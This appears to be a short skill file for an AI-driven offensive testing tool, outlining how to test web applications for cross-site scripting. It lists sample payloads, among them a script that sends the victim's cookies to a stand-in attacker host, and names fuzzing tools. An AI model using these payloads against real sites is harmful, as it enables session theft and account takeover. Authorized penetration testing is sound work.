# CyberStrikeAI Skill: XSS Vulnerability Testing

## Methodology
1. **Target Identification**: Locate all input fields, URL parameters, and headers that are reflected in the DOM.
2. **Context Analysis**: Determine if the reflection is inside an HTML tag, attribute, or JavaScript block.
3. **Payload Generation**: 
   - Basic: `<script>alert(1)</script>`
   - Bypassing: `<img src=x onerror=alert(1)>`
   - Data Exfiltration: `<script>fetch('http://attacker.com/log?c='+document.cookie)</script>`
4. **Automation**:
   - Use `dalfox` for rapid parameter analysis.
   - Use `ffuf` for custom payload fuzzing.

## Role Reference
- Best performed by the **Web App Scanner** role.
